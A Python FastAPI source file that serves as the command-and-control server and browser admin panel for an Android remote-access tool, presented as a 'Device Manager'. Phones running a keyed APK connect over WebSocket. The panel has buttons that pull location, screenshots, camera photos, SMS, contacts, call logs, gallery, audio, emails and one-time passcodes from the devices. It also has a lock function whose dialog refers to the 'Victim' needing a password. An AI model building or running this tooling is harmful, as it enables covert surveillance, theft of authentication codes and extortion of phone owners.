#!/usr/bin/env python3
import os, json, secrets, asyncio, datetime, socket
from pathlib import Path
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.middleware.cors import CORSMiddleware
import uvicorn

app = FastAPI()
app.add_middleware(
    CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"]
)

# ─── key storage ────────────────────────────────────────────────
KEYS_FILE = Path("keys.json")
KEYS = set()
MASTER_KEY = os.environ.get("MASTER_KEY", "").strip()


def load_keys():
    try:
        if KEYS_FILE.exists():
            data = json.loads(KEYS_FILE.read_text())
            KEYS.update(str(k) for k in data.get("keys", []))
    except Exception:
        pass


def save_keys():
    try:
        KEYS_FILE.write_text(json.dumps({"keys": sorted(KEYS)}))
    except Exception:
        pass


def validate_key(k: str) -> bool:
    if not k:
        return False
    if MASTER_KEY and k == MASTER_KEY:
        return True
    return k in KEYS


def generate_key() -> str:
    while True:
        k = str(secrets.randbelow(90000) + 10000)   # 10000 .. 99999
        if k not in KEYS:
            KEYS.add(k)
            save_keys()
            return k


load_keys()

# ─── runtime state ──────────────────────────────────────────────
DEVICES = {}          # device_id -> ws
DEVICE_NAMES = {}
DEVICE_IPS = {}
ADMIN_SOCKETS = []
COMMAND_LOG = []


def now_iso():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


# ─── key API ────────────────────────────────────────────────────
@app.post("/api/keys/generate")
async def api_generate():
    return {"key": generate_key()}


@app.post("/api/keys/add")
async def api_add(body: dict):
    k = str(body.get("key", "")).strip()
    if not k.isdigit() or len(k) != 5:
        return JSONResponse({"error": "key must be 5 digits"}, status_code=400)
    KEYS.add(k)
    save_keys()
    return {"ok": True, "key": k}


@app.get("/api/keys")
async def api_list():
    return {"keys": sorted(KEYS), "master": MASTER_KEY or None}


@app.delete("/api/keys/{key}")
async def api_delete(key: str):
    KEYS.discard(key)
    save_keys()
    return {"ok": True}


@app.post("/api/keys/validate")
async def api_validate(body: dict):
    return {"valid": validate_key(str(body.get("key", "")))}


# ─── WS: device ─────────────────────────────────────────────────
@app.websocket("/ws/device/{device_id}")
async def device_ws(ws: WebSocket, device_id: str):
    await ws.accept()
    ip = ws.client.host if ws.client else "?"
    try:
        hello = json.loads(await asyncio.wait_for(ws.receive_text(), timeout=10))
    except Exception:
        await ws.close(1008, "no hello")
        return

    token = str(hello.get("token", ""))
    if hello.get("type") != "hello" or not validate_key(token):
        try:
            await ws.send_text(json.dumps({"type": "rejected", "reason": "invalid token"}))
        except Exception:
            pass
        await ws.close(1008, "invalid token")
        return

    nm = (hello.get("name") or "").strip() or device_id
    DEVICES[device_id] = ws
    DEVICE_NAMES[device_id] = nm
    DEVICE_IPS[device_id] = ip

    try:
        await ws.send_text(json.dumps({"type": "welcome"}))
    except Exception:
        pass

    await broadcast({
        "type": "device_online", "device_id": device_id,
        "name": nm, "ip": ip,
    })

    try:
        while True:
            data = json.loads(await ws.receive_text())
            if data.get("type") == "hello":
                continue
            entry = {
                "type": "command_result", "device_id": device_id,
                "name": DEVICE_NAMES.get(device_id, device_id),
                "cmd": data.get("cmd"), "result": data.get("result"),
                "ts": now_iso(),
            }
            COMMAND_LOG.append(entry)
            await broadcast(entry)
    except WebSocketDisconnect:
        DEVICES.pop(device_id, None)
        DEVICE_NAMES.pop(device_id, None)
        DEVICE_IPS.pop(device_id, None)
        await broadcast({"type": "device_offline", "device_id": device_id})


# ─── WS: admin ──────────────────────────────────────────────────
@app.websocket("/ws/admin/{key}")
async def admin_ws(ws: WebSocket, key: str):
    if not validate_key(key):
        await ws.close(code=1008, reason="invalid key")
        return
    await ws.accept()
    ADMIN_SOCKETS.append(ws)

    await ws.send_text(json.dumps({
        "type": "device_list",
        "devices": [
            {"id": k, "name": DEVICE_NAMES.get(k, k), "ip": DEVICE_IPS.get(k, "")}
            for k in DEVICES
        ],
    }))
    await ws.send_text(json.dumps({
        "type": "log_history", "entries": COMMAND_LOG[-100:],
    }))

    try:
        while True:
            data = json.loads(await ws.receive_text())
            t = data.get("device_id")
            if t in DEVICES:
                await DEVICES[t].send_text(json.dumps(data))
            else:
                await ws.send_text(json.dumps({
                    "type": "error", "msg": f"device offline: {t}",
                }))
    except WebSocketDisconnect:
        if ws in ADMIN_SOCKETS:
            ADMIN_SOCKETS.remove(ws)


async def broadcast(payload):
    for a in list(ADMIN_SOCKETS):
        try:
            await a.send_text(json.dumps(payload))
        except Exception:
            if a in ADMIN_SOCKETS:
                ADMIN_SOCKETS.remove(a)


@app.get("/health")
async def health():
    return {"ok": True, "devices": len(DEVICES), "keys": len(KEYS)}


# ─── panel HTML ─────────────────────────────────────────────────
PANEL_HTML = r"""<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Device Manager — Admin</title>
<style>
*{box-sizing:border-box}
body{background:#0b1220;color:#e5edff;font-family:system-ui,-apple-system,sans-serif;margin:0;padding:16px;max-width:980px;margin:auto}
.overlay{position:fixed;inset:0;background:#0b1220;display:flex;align-items:center;justify-content:center;z-index:100;padding:20px;overflow:auto}
.kbox{background:#16325c;padding:28px;border-radius:14px;width:460px;max-width:95vw}
.kbox h2{margin:0 0 8px;font-size:22px;color:#fff}
.kbox p{margin:0 0 16px;font-size:13px;color:#9fc2ff}
.kbox h3{margin:20px 0 8px;font-size:14px;color:#7fb3ff;font-weight:600;letter-spacing:.5px}
.kbox label{display:block;font-size:12px;color:#9fc2ff;margin:8px 0 4px}
.kbox input{width:100%;padding:10px;background:#0b1220;color:#e5edff;border:1px solid #2a4d8f;border-radius:6px;font-size:16px;font-family:ui-monospace,monospace;letter-spacing:3px;text-align:center}
.kbox input:focus{outline:none;border-color:#22c55e}
.kbtn{width:100%;padding:12px;border:0;border-radius:8px;font-weight:700;font-size:14px;cursor:pointer;margin-top:8px}
.kbtn.green{background:#22c55e;color:#0a1a0a}
.kbtn.green:hover{background:#16a34a}
.kbtn.blue{background:#1e3a6e;color:#e5edff}
.kbtn.blue:hover{background:#2a4d8f}
.kbtn:disabled{opacity:.5;cursor:not-allowed}
.genbox{margin-top:16px;padding:18px;background:#0b1220;border-radius:8px;text-align:center;border:1px solid #1e3a6e}
.key-big{font-size:40px;font-family:ui-monospace,monospace;color:#4ade80;letter-spacing:10px;font-weight:700;margin:8px 0}
.krow{display:flex;gap:8px;margin-top:8px}
.krow button{flex:1;padding:8px;border:0;border-radius:6px;font-size:12px;font-weight:600;cursor:pointer}
.btn-copy{background:#334155;color:#fff}
.btn-use{background:#22c55e;color:#0a1a0a}
.err{color:#f87171;font-size:12px;margin-top:12px;min-height:16px;text-align:center}
.topbar{display:flex;justify-content:space-between;align-items:center;padding:8px 12px;background:#16325c;border-radius:8px;margin-bottom:12px;font-size:12px}
.topbar .key-lbl{color:#9fc2ff}
.topbar .key-val{color:#4ade80;font-family:ui-monospace,monospace;font-size:16px;font-weight:700;letter-spacing:2px;margin:0 8px}
.topbar button{background:transparent;border:1px solid #2a4d8f;color:#9fc2ff;padding:6px 10px;border-radius:6px;font-size:11px;cursor:pointer}
.topbar button:hover{background:#1e3a6e}
.hdr{text-align:center;padding:6px 0 12px}
.devbar{background:#16325c;padding:12px;border-radius:8px;margin-bottom:14px}
.devbar label{font-size:12px;color:#9fc2ff;display:block;margin-bottom:6px}
.devbar select{width:100%;padding:10px;background:#0b1220;color:#e5edff;border:1px solid #2a4d8f;border-radius:6px;font-size:14px}
.online{color:#4ade80;font-size:12px;margin-left:8px}
.offline{color:#f87171;font-size:12px;margin-left:8px}
.sect{font-size:12px;color:#7fb3ff;margin:14px 0 6px;letter-spacing:1px;font-weight:600}
.grid{display:grid;grid-template-columns:repeat(4,1fr);gap:8px}
.grid button{padding:16px 4px;border:0;border-radius:8px;background:#1e3a6e;color:#e5edff;font-size:12px;font-weight:600;cursor:pointer;transition:background .15s}
.grid button:hover{background:#2a4d8f}
.grid button:active{transform:scale(.97)}
.row2{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-top:8px}
.row2 button{padding:16px 4px;border:0;border-radius:8px;font-size:12px;font-weight:700;cursor:pointer}
.ring{background:#1e3a6e;color:#e5edff}
.vib{background:#22c55e;color:#0a1a0a}
.lock{background:#f59e0b;color:#1a1a1a}
.log{margin-top:16px;background:#08101d;border-radius:8px;padding:12px;height:280px;overflow:auto;font-family:ui-monospace,monospace;font-size:12px;border-top:2px solid #1e3a6e}
.log .ok{color:#4ade80;white-space:pre-wrap;margin-bottom:10px}
.log .err{color:#f87171;white-space:pre-wrap;margin-bottom:10px}
.log .info{color:#7fb3ff;white-space:pre-wrap;margin-bottom:10px}
.modal{position:fixed;inset:0;background:rgba(0,0,0,.85);display:none;align-items:center;justify-content:center;z-index:10;padding:20px}
.modal.on{display:flex}
.box{background:#1a1d29;padding:24px;border-radius:14px;width:380px;max-width:95vw}
.box h3{margin:0 0 8px;font-size:18px;color:#fff}
.box p{font-size:13px;color:#cbd5e1;margin:0 0 8px}
.box .skull{font-size:36px;text-align:center;margin:12px 0}
.box input{width:100%;padding:10px 0;background:transparent;border:0;border-bottom:2px solid #94a3b8;color:#fff;font-size:16px;margin:12px 0;outline:none}
.box .acts{display:flex;justify-content:flex-end;gap:8px;margin-top:12px}
.box button{padding:10px 18px;border:0;border-radius:8px;background:#334155;color:#fff;cursor:pointer;font-weight:600;font-size:13px}
.box button.primary{background:#22c55e;color:#0a1a0a}
.status-bar{font-size:12px;color:#7fb3ff;margin-top:8px;text-align:center;padding:8px}
.section-box{background:#08101d;border-radius:8px;padding:12px;margin-top:12px;border-top:2px solid #1e3a6e}
.section-box h4{margin:0 0 8px;font-size:13px;color:#7fb3ff;font-weight:600}
.section-box .item{background:#0b1220;border-radius:6px;padding:8px;margin-bottom:6px;font-size:12px;border-left:3px solid #1e3a6e}
.section-box .item strong{color:#fff}
.section-box .item small{color:#94a3b8;display:block;margin-top:2px}
.gallery{display:grid;grid-template-columns:repeat(auto-fill,minmax(90px,1fr));gap:6px}
.gallery img{width:100%;height:90px;object-fit:cover;border-radius:6px;cursor:pointer;background:#111}
.gallery .photo-item{position:relative}
.gallery .photo-item small{position:absolute;bottom:0;left:0;right:0;background:rgba(0,0,0,.6);font-size:9px;padding:2px;color:#fff}
.fullview{max-width:90vw;max-height:90vh}
audio{width:100%;margin-bottom:6px}
</style></head><body>

<!-- KEY SCREEN -->
<div id="keyScreen" class="overlay">
  <div class="kbox">
    <h2>Admin Access</h2>
    <p>Generate a 5-digit key or enter an existing one. This key is used to connect the panel and to build the APK.</p>

    <h3>① GENERATE NEW KEY</h3>
    <button id="genBtn" class="kbtn green" onclick="genKey()">🎲 Generate Random Key</button>
    <div id="genBox" class="genbox" style="display:none">
      <div style="font-size:11px;color:#7fb3ff">KEY GENERATED — PUT THIS IN APK ASSETS</div>
      <div id="genKeyVal" class="key-big">-----</div>
      <div class="krow">
        <button class="btn-copy" onclick="copyGenKey()">📋 Copy</button>
        <button class="btn-use" onclick="useGenKey()">Use This Key →</button>
      </div>
    </div>

    <h3 style="margin-top:24px">② OR ENTER EXISTING KEY</h3>
    <label>5-digit key</label>
    <input id="manualKey" placeholder="12345" maxlength="5" inputmode="numeric"/>
    <button class="kbtn blue" onclick="useManualKey()">Connect with This Key</button>

    <div id="keyErr" class="err"></div>
  </div>
</div>

<!-- MAIN PANEL -->
<div id="app" style="display:none">

  <div class="topbar">
    <div>
      <span class="key-lbl">KEY</span>
      <span class="key-val" id="currentKey">-----</span>
      <button onclick="copyCurrentKey()">📋 copy</button>
    </div>
    <button onclick="changeKey()">change key</button>
  </div>

  <div class="hdr"><h1>Admin Panel</h1></div>

  <div class="devbar">
    <label>ALL DEVICES</label>
    <div style="display:flex;align-items:center">
      <select id="dev" style="flex:1"><option>waiting for device...</option></select>
      <span id="status" class="offline">● offline</span>
    </div>
  </div>

  <div class="sect">SEND COMMANDS</div>
  <div class="grid">
    <button onclick="send('location')">Location</button>
    <button onclick="send('screenshot')">Screenshot</button>
    <button onclick="send('front_cam')">Front Cam</button>
    <button onclick="send('back_cam')">Back Cam</button>
    <button onclick="send('clipboard')">Clipboard</button>
    <button onclick="send('apps')">Apps</button>
    <button onclick="send('contacts')">Contacts</button>
    <button onclick="send('calls')">Calls</button>
    <button onclick="send('sms')">SMS</button>
    <button onclick="send('battery')">Battery</button>
    <button onclick="send('device')">Device</button>
    <button onclick="send('gallery')">Gallery</button>
    <button onclick="send('audio')">Audio</button>
    <button onclick="send('torch_on')">Torch ON</button>
    <button onclick="send('torch_off')">Torch OFF</button>
    <button onclick="send('wifi')">WiFi</button>
    <button onclick="send('otp')">OTP</button>
    <button onclick="send('emails')">Emails</button>
  </div>
  <div class="row2">
    <button class="ring" onclick="send('ring')">Ring</button>
    <button class="vib" onclick="send('vibrate')">Vibrate</button>
    <button class="lock" onclick="openLock()">Lock</button>
  </div>

  <div class="section-box" id="otpBox" style="display:none">
    <h4>OTP NOTIFICATIONS (last 5 min)</h4><div id="otpList"></div>
  </div>
  <div class="section-box" id="emailBox" style="display:none">
    <h4>RECENT EMAILS (last 60 min)</h4><div id="emailList"></div>
  </div>
  <div class="section-box" id="galleryBox" style="display:none">
    <h4>GALLERY</h4><div class="gallery" id="galleryGrid"></div>
  </div>
  <div class="section-box" id="audioBox" style="display:none">
    <h4>AUDIO RECORDINGS</h4><div id="audioList"></div>
  </div>

  <div class="sect">COMMAND STATUS</div>
  <div id="log" class="log"></div>

  <div class="modal" id="lockModal"><div class="box">
    <h3>Lock Device</h3>
    <p>Enter password. Victim needs this password to unlock.</p>
    <div class="skull">☠️</div>
    <input id="lockPw" placeholder="••••" autocomplete="off"/>
    <div class="acts">
      <button onclick="closeLock()">Cancel</button>
      <button class="primary" onclick="confirmLock()">LOCK</button>
    </div>
  </div></div>

  <div class="modal" id="photoModal"><div><img id="photoImg" class="fullview" src=""/></div></div>

  <div class="status-bar" id="conn">not connected</div>
</div>

<script>
const KEY_STORE = 'dm_admin_key_v1';
const logEl = document.getElementById('log');
const devSel = document.getElementById('dev');
const statusEl = document.getElementById('status');
const connEl = document.getElementById('conn');
let selected = null, devices = new Map(), ws, currentKey = null, retryTimer = null;

// ─── key generation ──────────────────────────────────────
async function genKey() {
  const btn = document.getElementById('genBtn');
  btn.disabled = true; btn.textContent = 'generating...';
  try {
    const r = await fetch('/api/keys/generate', { method: 'POST' });
    const d = await r.json();
    document.getElementById('genKeyVal').textContent = d.key;
    document.getElementById('genBox').style.display = 'block';
    document.getElementById('keyErr').textContent = '';
    document.getElementById('manualKey').value = d.key;
  } catch (e) {
    document.getElementById('keyErr').textContent = 'failed: ' + e.message;
  } finally {
    btn.disabled = false; btn.textContent = '🎲 Generate Another';
  }
}
function copyGenKey() {
  const k = document.getElementById('genKeyVal').textContent;
  navigator.clipboard.writeText(k).then(() => {
    document.getElementById('keyErr').textContent = 'copied: ' + k;
    document.getElementById('keyErr').style.color = '#4ade80';
    setTimeout(() => {
      document.getElementById('keyErr').textContent = '';
      document.getElementById('keyErr').style.color = '#f87171';
    }, 2000);
  });
}
function useGenKey() {
  const k = document.getElementById('genKeyVal').textContent;
  if (!/^\d{5}$/.test(k)) return;
  localStorage.setItem(KEY_STORE, k);
  startPanel(k);
}

// ─── manual key ──────────────────────────────────────────
async function useManualKey() {
  const k = document.getElementById('manualKey').value.trim();
  if (!/^\d{5}$/.test(k)) {
    document.getElementById('keyErr').textContent = 'key must be 5 digits';
    return;
  }
  const r = await fetch('/api/keys/validate', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ key: k }),
  });
  const d = await r.json();
  if (!d.valid) {
    document.getElementById('keyErr').textContent = 'invalid key — not registered on server';
    return;
  }
  localStorage.setItem(KEY_STORE, k);
  startPanel(k);
}

// ─── panel startup ───────────────────────────────────────
function startPanel(k) {
  currentKey = k;
  document.getElementById('keyScreen').style.display = 'none';
  document.getElementById('app').style.display = 'block';
  document.getElementById('currentKey').textContent = k;
  connect();
}
function changeKey() {
  localStorage.removeItem(KEY_STORE);
  if (ws) { try { ws.close(); } catch {} }
  if (retryTimer) clearTimeout(retryTimer);
  document.getElementById('app').style.display = 'none';
  document.getElementById('keyScreen').style.display = 'flex';
  document.getElementById('genBox').style.display = 'none';
  document.getElementById('manualKey').value = '';
  document.getElementById('genBtn').textContent = '🎲 Generate Random Key';
  document.getElementById('keyErr').textContent = '';
  devices = new Map(); selected = null; logEl.innerHTML = '';
  devSel.innerHTML = '<option>waiting for device...</option>';
  statusEl.textContent = '● offline'; statusEl.className = 'offline';
}
function copyCurrentKey() {
  navigator.clipboard.writeText(currentKey || '');
  addLog('key copied: ' + currentKey, 'info');
}

// ─── ws ──────────────────────────────────────────────────
function connect() {
  if (!currentKey) return;
  const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
  const url = proto + location.host + '/ws/admin/' + currentKey;
  connEl.textContent = 'connecting...';
  connEl.style.color = '#7fb3ff';
  try { ws = new WebSocket(url); } catch (e) {
    connEl.textContent = 'bad url: ' + e.message;
    connEl.style.color = '#f87171';
    return;
  }
  ws.onopen = () => { connEl.textContent = 'connected'; connEl.style.color = '#4ade80'; };
  ws.onclose = (e) => {
    connEl.textContent = `disconnected (${e.code}) — retrying`;
    connEl.style.color = '#f87171';
    retryTimer = setTimeout(connect, 2000);
  };
  ws.onerror = () => { connEl.textContent = 'ws error'; connEl.style.color = '#f87171'; };
  ws.onmessage = e => {
    try { handle(JSON.parse(e.data)); }
    catch (err) { addLog('bad json: ' + err.message, 'err'); }
  };
}

function handle(d) {
  if (d.type === 'device_list') {
    devices = new Map(d.devices.map(x => [x.id, x.name]));
    renderDevices();
  }
  if (d.type === 'device_online') {
    devices.set(d.device_id, d.name || d.device_id);
    renderDevices();
    addLog(`DEVICE ONLINE | ${d.name} (${d.device_id}) from ${d.ip||'?'}`, 'info');
  }
  if (d.type === 'device_name') {
    devices.set(d.device_id, d.name || d.device_id);
    renderDevices();
  }
  if (d.type === 'device_offline') {
    devices.delete(d.device_id);
    renderDevices();
    addLog(`DEVICE OFFLINE | ${d.device_id}`, 'err');
  }
  if (d.type === 'log_history') d.entries.forEach(x => renderResult(x, true));
  if (d.type === 'command_result') renderResult(d, false);
  if (d.type === 'error') addLog(d.msg, 'err');
}

function renderResult(d, silent) {
  const r = d.result;
  if (d.cmd === 'otp' && Array.isArray(r)) { renderOtp(r); if (!silent) addLog(`DONE | otp | ${d.name || d.device_id} — ${r.length} OTP(s)`, 'ok'); return; }
  if (d.cmd === 'emails' && r && r.emails) { renderEmails(r.emails); if (!silent) addLog(`DONE | emails | ${d.name || d.device_id} — ${r.emails.length} email(s)`, 'ok'); return; }
  if (d.cmd === 'gallery' && r && r.photos) { renderGallery(r.photos); if (!silent) addLog(`DONE | gallery | ${d.name || d.device_id} — ${r.photos.length} photo(s)`, 'ok'); return; }
  if (d.cmd === 'gallery_full' && r && r.image_base64) { showPhoto(r.image_base64); return; }
  if (d.cmd === 'screenshot' && r && r.image_base64) { showPhoto(r.image_base64); if (!silent) addLog(`DONE | screenshot | ${d.name || d.device_id} — ${r.size} bytes`, 'ok'); return; }
  if ((d.cmd === 'front_cam' || d.cmd === 'back_cam') && r && r.image_base64) { showPhoto(r.image_base64); if (!silent) addLog(`DONE | ${d.cmd} | ${d.name || d.device_id} — ${r.size} bytes`, 'ok'); return; }
  if (d.cmd === 'audio' && r && r.audio_base64) { playAudio(r.audio_base64); if (!silent) addLog(`DONE | audio | ${d.name || d.device_id} — ${r.size} bytes, ${r.seconds}s`, 'ok'); return; }
  if (d.cmd === 'location' && r && r.maps_url) { addLog(`DONE | location | ${d.name || d.device_id}\nlat: ${r.lat}, lon: ${r.lon}\nMaps: ${r.maps_url}`, 'ok'); return; }
  const bad = typeof r === 'string' && (r.startsWith('ERROR') || r.startsWith('unknown'));
  addLog(`DONE | ${d.cmd} | ${d.name || d.device_id}\nResult: ${fmt(r)}\n${d.ts}`, bad ? 'err' : 'ok');
}
function fmt(r) { return typeof r === 'object' ? JSON.stringify(r, null, 2) : String(r); }

function renderDevices() {
  const arr = [...devices.entries()];
  if (!arr.length) {
    devSel.innerHTML = '<option>waiting for device...</option>';
    selected = null;
    statusEl.textContent = '● offline'; statusEl.className = 'offline';
    return;
  }
  devSel.innerHTML = arr.map(([id, name]) =>
    `<option value="${id}">${escape(name)} · ${id}</option>`).join('');
  if (!selected || !devices.has(selected)) selected = arr[0][0];
  devSel.value = selected;
  statusEl.textContent = '● online'; statusEl.className = 'online';
}
devSel.onchange = () => selected = devSel.value;

function send(cmd, args = {}) {
  if (!selected) return addLog('no device online', 'err');
  if (!ws || ws.readyState !== 1) return addLog('ws not connected', 'err');
  ws.send(JSON.stringify({ device_id: selected, cmd, args }));
  addLog(`SENT | ${cmd} → ${devices.get(selected) || selected}`, 'info');
}
function openLock() { document.getElementById('lockModal').classList.add('on'); }
function closeLock() { document.getElementById('lockModal').classList.remove('on'); }
function confirmLock() {
  const pw = document.getElementById('lockPw').value.trim() || '123';
  send('lock_device', { password: pw });
  closeLock();
}
function addLog(t, cls = 'ok') {
  const p = document.createElement('div');
  p.className = cls; p.textContent = t; logEl.prepend(p);
}
function renderOtp(list) {
  const box = document.getElementById('otpBox'); const el = document.getElementById('otpList');
  box.style.display = 'block';
  if (!list.length) { el.innerHTML = '<div class="item">No OTP in last 5 min</div>'; return; }
  el.innerHTML = list.map(x =>
    `<div class="item"><strong>${escape(x.app)}</strong> — ${escape(x.title)}<br><span style="color:#4ade80">${escape(x.text)}</span><small>${x.iso} · ${x.ago_sec}s ago</small></div>`
  ).join('');
}
function renderEmails(list) {
  const box = document.getElementById('emailBox'); const el = document.getElementById('emailList');
  box.style.display = 'block';
  if (!list.length) { el.innerHTML = '<div class="item">No emails</div>'; return; }
  el.innerHTML = list.map(x =>
    `<div class="item"><strong>${escape(x.subject || '(no subject)')}</strong><small>from: ${escape(x.from)}</small><small style="color:#cbd5e1">${escape((x.preview || '').slice(0, 300))}</small></div>`
  ).join('');
}
function renderGallery(photos) {
  const box = document.getElementById('galleryBox'); const grid = document.getElementById('galleryGrid');
  box.style.display = 'block';
  if (!photos.length) { grid.innerHTML = '<div class="item">No photos</div>'; return; }
  grid.innerHTML = photos.map(p =>
    `<div class="photo-item" onclick="loadPhoto(${p.id})"><img src="data:image/jpeg;base64,${p.thumb}"/><small>${escape(p.name)}</small></div>`
  ).join('');
}
function loadPhoto(id) { send('gallery_full', { id }); }
function showPhoto(b64) {
  document.getElementById('photoImg').src = 'data:image/jpeg;base64,' + b64;
  document.getElementById('photoModal').classList.add('on');
}
document.getElementById('photoModal').onclick = () =>
  document.getElementById('photoModal').classList.remove('on');

function playAudio(b64) {
  const box = document.getElementById('audioBox');
  const list = document.getElementById('audioList');
  box.style.display = 'block';
  try {
    const binary = atob(b64);
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
    const blob = new Blob([bytes], { type: 'audio/mp4' });
    const url = URL.createObjectURL(blob);
    const audio = document.createElement('audio');
    audio.controls = true; audio.src = url;
    list.prepend(audio);
    audio.play().catch(() => {});
  } catch (e) { addLog('audio decode failed: ' + e.message, 'err'); }
}
function escape(s) {
  return String(s).replace(/[&<>"']/g, c => ({
    '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'
  }[c]));
}

// ─── boot ────────────────────────────────────────────────
const savedKey = localStorage.getItem(KEY_STORE);
if (savedKey && /^\d{5}$/.test(savedKey)) {
  startPanel(savedKey);
} else {
  document.getElementById('keyScreen').style.display = 'flex';
  document.getElementById('app').style.display = 'none';
}
</script>
</body></html>"""


@app.get("/", response_class=HTMLResponse)
async def panel():
    return PANEL_HTML


# ─── entrypoint ─────────────────────────────────────────────────
if __name__ == "__main__":
    print("\n[+] Device Manager server running")
    print(f"    Local: http://127.0.0.1:8000/")
    print(f"    LAN:   http://{lan_ip()}:8000/")
    if MASTER_KEY:
        print(f"    Master key: {MASTER_KEY}")
    print("    Open the panel in browser → click 'Generate Key' → copy key for APK build\n")
    uvicorn.run(app, host="0.0.0.0", port=8000)